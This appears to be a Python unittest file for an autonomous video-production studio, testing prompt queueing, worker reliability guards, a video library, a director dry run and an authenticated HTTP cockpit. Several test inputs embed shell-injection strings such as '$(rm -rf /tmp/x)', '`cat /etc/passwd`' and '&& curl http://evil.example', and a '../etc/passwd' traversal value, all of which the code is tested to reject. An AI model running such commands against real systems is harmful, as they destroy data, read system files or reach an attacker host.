"""Tests for the autonomous studio: video library, prompt studio, reliability, and director."""

from __future__ import annotations

import json
import tempfile
import threading
import unittest
from datetime import datetime, timezone
from pathlib import Path
from urllib.error import HTTPError
from urllib.request import Request, urlopen

from porchlight.ops import cockpit, director, prompt_studio, reliability, video_library


class PromptStudioTest(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.db = Path(self.tmp.name) / "prompt-studio.sqlite"

    def tearDown(self):
        self.tmp.cleanup()

    def _by_id(self, pid: str):
        for p in prompt_studio.list_prompts(self.db):
            if p["prompt_id"] == pid:
                return p
        return None

    def test_manual_priority_over_autonomous_and_transitions(self):
        auto = prompt_studio.submit_prompt(
            self.db,
            "director",
            {
                "prompt_text": "An autonomous mystery about a flickering lighthouse signal.",
                "priority": 99,
            },
            source="autonomous",
            now=100.0,
        )
        manual_low = prompt_studio.submit_prompt(
            self.db,
            "ace@example.com",
            {"prompt_text": "A tense vertical short about a midnight subway stall.", "priority": 20},
            source="manual",
            now=101.0,
        )
        manual_high = prompt_studio.submit_prompt(
            self.db,
            "ace@example.com",
            {
                "prompt_text": "A rooftop chase across neon billboards in pouring rain.",
                "priority": 90,
            },
            source="manual",
            now=102.0,
        )
        nxt = prompt_studio.next_eligible(self.db)
        self.assertEqual(nxt["prompt_id"], manual_high["prompt_id"])

        prompt_studio.transition(
            self.db, manual_high["prompt_id"], "ace@example.com", "pause", now=103.0
        )
        self.assertEqual(prompt_studio.next_eligible(self.db)["prompt_id"], manual_low["prompt_id"])

        prompt_studio.transition(
            self.db, manual_high["prompt_id"], "ace@example.com", "resume", now=104.0
        )
        self.assertEqual(prompt_studio.next_eligible(self.db)["prompt_id"], manual_high["prompt_id"])

        # Restart recovery: checkpoint persists across fresh DB connections
        prompt_studio.transition(
            self.db,
            manual_high["prompt_id"],
            "director",
            "start",
            checkpoint={"stage": "scripting", "job_id": "job-1"},
            now=105.0,
        )
        prompt_studio.transition(
            self.db,
            manual_high["prompt_id"],
            "director",
            "checkpoint",
            checkpoint={"stage": "rendering", "job_id": "job-1", "frames_done": 120},
            now=106.0,
        )
        reloaded = self._by_id(manual_high["prompt_id"])
        self.assertEqual(reloaded["state"], "running")
        self.assertEqual(reloaded["checkpoint"]["frames_done"], 120)

        # Cancel & retry
        prompt_studio.transition(
            self.db, manual_low["prompt_id"], "ace@example.com", "cancel", now=107.0
        )
        self.assertEqual(self._by_id(manual_low["prompt_id"])["state"], "canceled")
        prompt_studio.transition(
            self.db, manual_low["prompt_id"], "ace@example.com", "retry", now=108.0
        )
        self.assertEqual(self._by_id(manual_low["prompt_id"])["state"], "queued")
        self.assertEqual(auto["source"], "autonomous")

    def test_shell_injection_rejected(self):
        bad_prompts = [
            "Make a movie $(rm -rf /tmp/x) right now please",
            "Render a scene with `cat /etc/passwd` in the background",
            "Create a thriller; bash -c whoami",
            "Story about a hero && curl http://evil.example",
            "Story with null\x00byte inside text here",
            "too short",
        ]
        for text in bad_prompts:
            with self.assertRaises(ValueError, msg=f"should reject: {text!r}"):
                prompt_studio.submit_prompt(self.db, "ace@example.com", {"prompt_text": text})

    def test_settings_enforce_no_paid_apis_and_no_auto_publish(self):
        s = prompt_studio.update_settings(
            self.db,
            "ace@example.com",
            {"autonomous_enabled": True, "daily_target": 4, "min_disk_free_gb": 11.0},
        )
        self.assertTrue(s["autonomous_enabled"])
        self.assertFalse(s["allow_paid_apis"])
        self.assertEqual(s["publishing_mode"], "manual_approval_only")
        with self.assertRaises(ValueError):
            prompt_studio.update_settings(self.db, "ace@example.com", {"min_disk_free_gb": 5.0})


class ReliabilityTest(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.db = Path(self.tmp.name) / "reliability.sqlite"

    def tearDown(self):
        self.tmp.cleanup()

    def test_bounded_retries_and_worker_quarantine(self):
        r1 = reliability.record_chunk_failure(
            self.db,
            "job-a",
            "0001-0100",
            "ps4",
            "timeout",
            max_retries=2,
            quarantine_threshold=3,
            now=100.0,
        )
        self.assertTrue(r1["retry_allowed"])
        self.assertFalse(r1["worker_quarantined"])

        r2 = reliability.record_chunk_failure(
            self.db,
            "job-a",
            "0001-0100",
            "ps4",
            "timeout",
            max_retries=2,
            quarantine_threshold=3,
            now=110.0,
        )
        self.assertTrue(r2["retry_allowed"])
        self.assertFalse(r2["worker_quarantined"])

        r3 = reliability.record_chunk_failure(
            self.db,
            "job-a",
            "0001-0100",
            "ps4",
            "timeout",
            max_retries=2,
            quarantine_threshold=3,
            now=120.0,
        )
        self.assertFalse(r3["retry_allowed"])
        self.assertTrue(r3["worker_quarantined"])
        q, _ = reliability.is_quarantined(self.db, "ps4", now=200.0)
        self.assertTrue(q)

        # Success clears quarantine
        reliability.record_chunk_success(self.db, "job-a", "0101-0200", "ps4", now=210.0)
        q2, _ = reliability.is_quarantined(self.db, "ps4", now=211.0)
        self.assertFalse(q2)

        codes = {a["code"] for a in reliability.list_alerts(self.db)}
        self.assertTrue(any(c.startswith("CHUNK_EXHAUSTED:") for c in codes))
        self.assertTrue(any(c.startswith("WORKER_QUARANTINED:") for c in codes))

    def test_guards_thermal_disconnect_and_disk(self):
        checked_at = datetime.fromtimestamp(1000.0, tz=timezone.utc).isoformat()
        snap = {
            "checked_at": checked_at,
            "nodes": [
                {
                    "worker": "ps4",
                    "online": True,
                    "temperature": [{"c": 73.5}],
                    "disk": {"free": 150 * 1024**3},
                },
                {
                    "worker": "vps",
                    "online": True,
                    "temperature": [],
                    "disk": {"free": int(11.2 * 1024**3)},
                },
            ],
        }
        g = reliability.evaluate_guards(
            snap,
            disk_free_bytes=int(11.2 * 1024**3),
            reliability_db=self.db,
            record_alerts=True,
            now=1010.0,
        )
        self.assertTrue(g["ok"])
        self.assertEqual(g["eligible_workers"], ["vps"])
        self.assertFalse(g["workers"]["ps4"]["eligible"])

        # Disk below 10.5 GiB blocks everything
        g_low = reliability.evaluate_guards(
            snap,
            disk_free_bytes=int(9.8 * 1024**3),
            reliability_db=self.db,
            record_alerts=True,
            now=1020.0,
        )
        self.assertFalse(g_low["ok"])
        self.assertTrue(any("disk" in r.lower() for r in g_low["blockers"]))

        # Worker disconnect
        snap_off = {
            "checked_at": datetime.fromtimestamp(1030.0, tz=timezone.utc).isoformat(),
            "nodes": [
                {"worker": "ps4", "online": False, "temperature": [], "disk": {}},
                {"worker": "vps", "online": False, "temperature": [], "disk": {}},
            ],
        }
        g_off = reliability.evaluate_guards(
            snap_off,
            disk_free_bytes=int(12.0 * 1024**3),
            reliability_db=self.db,
            record_alerts=True,
            now=1035.0,
        )
        self.assertFalse(g_off["ok"])
        self.assertEqual(g_off["eligible_workers"], [])


class VideoLibraryAndDirectorTest(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.root = Path(self.tmp.name)
        self.state = self.root / "state"
        (self.state / "demo-assembly").mkdir(parents=True)
        self.mp4 = self.state / "demo-assembly" / "demo-final.mp4"
        self.mp4.write_bytes(b"\x00\x00\x00\x18ftypmp42" + b"A" * 200)
        (self.state / "demo-assembly" / "preview.mp4").write_bytes(b"preview-skip")
        (self.state / "demo-assembly" / "production-meta.json").write_text(
            json.dumps({"prompt": "Neon rain chase", "script": "Scene 1"}), encoding="utf-8"
        )
        self.lib_db = self.root / "library.sqlite"

    def tearDown(self):
        self.tmp.cleanup()

    def test_video_library_index_review_range_and_traversal(self):
        videos = video_library.sync_index(self.state, self.lib_db, now=1000.0)
        self.assertEqual(len(videos), 1)
        vid = videos[0]["video_id"]
        self.assertEqual(videos[0]["review_state"], "pending")
        self.assertEqual(videos[0]["metadata"]["prompt"], "Neon rain chase")

        updated = video_library.record_review(
            self.lib_db, vid, "ace@example.com", "approved", "Great pacing", now=1005.0
        )
        self.assertEqual(updated["review_state"], "approved")
        self.assertFalse(updated["publish_allowed"])

        self.assertEqual(
            video_library.resolve_video_path(self.state, self.lib_db, vid), self.mp4.resolve()
        )
        self.assertIsNone(video_library.resolve_video_path(self.state, self.lib_db, "../etc/passwd"))
        self.assertEqual(video_library.parse_range("bytes=0-15", 224), (0, 15))
        self.assertEqual(video_library.parse_range("bytes=-10", 224), (214, 223))
        with self.assertRaises(ValueError):
            video_library.parse_range("bytes=999-1000", 224)

    def test_director_dry_run_never_writes_live_state(self):
        ws = self.state / "worker-status.json"
        ws.write_text(
            json.dumps(
                {
                    "checked_at": datetime.fromtimestamp(2000.0, tz=timezone.utc).isoformat(),
                    "nodes": [
                        {
                            "worker": "ps4",
                            "online": True,
                            "temperature": [{"c": 65.0}],
                            "disk": {"free": 180 * 1024**3},
                        },
                        {
                            "worker": "vps",
                            "online": True,
                            "temperature": [],
                            "disk": {"free": int(11.5 * 1024**3)},
                        },
                    ],
                }
            ),
            encoding="utf-8",
        )
        staging = self.root / "staging"
        cfg = {
            "state_dir": str(self.state),
            "worker_status": str(ws),
            "prompt_db": str(self.root / "prompt-studio.sqlite"),
            "library_db": str(self.lib_db),
            "reliability_db": str(self.root / "reliability.sqlite"),
            "staging_dir": str(staging),
            "live_enabled": False,
        }
        p = prompt_studio.submit_prompt(
            cfg["prompt_db"],
            "ace@example.com",
            {
                "prompt_text": "A lone courier races across a flooded train yard at dusk.",
                "duration_s": 60,
            },
            source="manual",
            now=1990.0,
        )
        res = director.run_tick(cfg, live=False, now=2005.0)
        self.assertEqual(res["mode"], "dry_run")
        self.assertTrue(res["guards"]["ok"])
        self.assertEqual(res["selection_reason"], "queued_manual_prompt")
        self.assertEqual(res["planned_production"]["source"], "manual")
        self.assertEqual(res["writes_performed"], [])
        self.assertFalse(res["spending_policy"]["allow_paid_apis"])
        self.assertFalse(staging.exists())
        # Prompt remains queued in dry-run
        prompts = prompt_studio.list_prompts(cfg["prompt_db"])
        self.assertEqual(prompts[0]["prompt_id"], p["prompt_id"])
        self.assertEqual(prompts[0]["state"], "queued")


class CockpitStudioHttpTest(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.root = Path(self.tmp.name)
        self.state = self.root / "state"
        (self.state / "clip-assembly").mkdir(parents=True)
        (self.state / "clip-assembly" / "clip.mp4").write_bytes(b"0123456789" * 20)
        self.cfg = {
            "schema": 1,
            "enabled": True,
            "verified_serve_identity": True,
            "origin": "https://frostwatch.tail.ts.net",
            "operators": ["ace@example.com"],
            "control_db": str(self.root / "control.sqlite"),
            "dashboard_state": str(self.state),
            "controller_db": str(self.root / "controller.sqlite"),
            "dispatcher_gate_status": str(self.root / "gate.json"),
        }
        self.server = cockpit.create_server(self.cfg, 0)
        self.port = self.server.server_address[1]
        self.thread = threading.Thread(target=self.server.serve_forever, daemon=True)
        self.thread.start()

    def tearDown(self):
        self.server.shutdown()
        self.server.server_close()
        self.tmp.cleanup()

    def _req(self, path, method="GET", body=None, headers=None):
        h = {
            "Host": "frostwatch.tail.ts.net",
            "Tailscale-User-Login": "ace@example.com",
        }
        if headers:
            h.update(headers)
        data = None
        if body is not None:
            data = json.dumps(body).encode()
            h["Content-Type"] = "application/json"
            h["Origin"] = self.cfg["origin"]
        req = Request(f"http://127.0.0.1:{self.port}{path}", data=data, headers=h, method=method)
        return urlopen(req)

    def test_library_and_prompt_studio_http_flow(self):
        # Unauthenticated rejected
        with self.assertRaises(HTTPError) as ctx:
            urlopen(f"http://127.0.0.1:{self.port}/api/library")
        self.assertEqual(ctx.exception.code, 403)

        # GET /library and /api/library
        self.assertEqual(self._req("/library").status, 200)
        lib = json.loads(self._req("/api/library").read())
        csrf = lib["csrf"]
        vid = lib["library"]["videos"][0]["video_id"]

        # Range 206 streaming
        r206 = self._req(f"/api/library/video/{vid}", headers={"Range": "bytes=0-9"})
        self.assertEqual(r206.status, 206)
        self.assertEqual(r206.read(), b"0123456789")

        # POST review
        rev = json.loads(
            self._req(
                "/api/library/review",
                method="POST",
                body={"video_id": vid, "decision": "approved", "notes": "Clean"},
                headers={"X-PlotRoar-CSRF": csrf},
            ).read()
        )
        self.assertEqual(rev["video"]["review_state"], "approved")
        self.assertFalse(rev["publish_allowed"])

        # Prompt Studio GET + POST submit + reject shell injection
        self.assertEqual(self._req("/prompt-studio").status, 200)
        ps = json.loads(self._req("/api/prompts").read())
        sub = json.loads(
            self._req(
                "/api/prompts",
                method="POST",
                body={
                    "action": "submit",
                    "payload": {
                        "prompt_text": "An animated mystery on a snowbound mountain tram.",
                        "duration_s": 60,
                        "priority": 85,
                    },
                },
                headers={"X-PlotRoar-CSRF": ps["csrf"]},
            ).read()
        )
        self.assertEqual(sub["prompt"]["source"], "manual")

        with self.assertRaises(HTTPError) as bad:
            self._req(
                "/api/prompts",
                method="POST",
                body={"action": "submit", "payload": {"prompt_text": "Break out $(id) right now"}},
                headers={"X-PlotRoar-CSRF": ps["csrf"]},
            )
        self.assertEqual(bad.exception.code, 400)


if __name__ == "__main__":
    unittest.main()
